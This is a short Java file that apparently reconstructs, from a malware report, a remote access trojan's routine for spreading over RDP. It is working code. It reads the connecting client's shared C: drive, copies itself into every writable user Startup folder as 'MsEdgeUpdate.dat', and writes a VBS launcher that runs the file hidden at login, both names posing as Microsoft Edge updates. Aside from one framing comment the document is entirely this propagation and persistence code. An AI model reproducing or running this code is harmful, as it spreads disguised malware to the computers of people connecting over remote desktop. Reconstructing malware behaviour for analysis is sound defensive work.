import java.nio.file.*;
import java.io.IOException;

// Behavior reconstruction from the report; no entry point or RAT payload.
class SpreadReconstruction {
    static void rdpSpread(Path installed) throws IOException {
        Path marker = installed.resolveSibling(".spread_done");
        if (Files.exists(marker)) return;
        Path users = Paths.get("\\\\tsclient\\C\\Users");
        if (!Files.isReadable(users)) return;
        int count = 0;
        try (DirectoryStream<Path> profiles = Files.newDirectoryStream(users)) {
            for (Path profile : profiles) {
                String name = profile.getFileName().toString();
                if (name.equals("Default") || name.equals("Default User") ||
                    name.equals("Public") || name.equals("All Users")) continue;
                Path startup = profile.resolve("AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup");
                if (!Files.isWritable(startup)) continue;
                Path target = startup.resolve("MsEdgeUpdate.dat");
                Files.copy(installed, target, StandardCopyOption.REPLACE_EXISTING);
                Files.writeString(startup.resolve("MsEdgeAutoLaunch.vbs"),
                    "CreateObject(\"WScript.Shell\").Run \"javaw -jar MsEdgeUpdate.dat\", 0, False");
                count++;
            }
        }
        if (count > 0) Files.createFile(marker);
    }
}
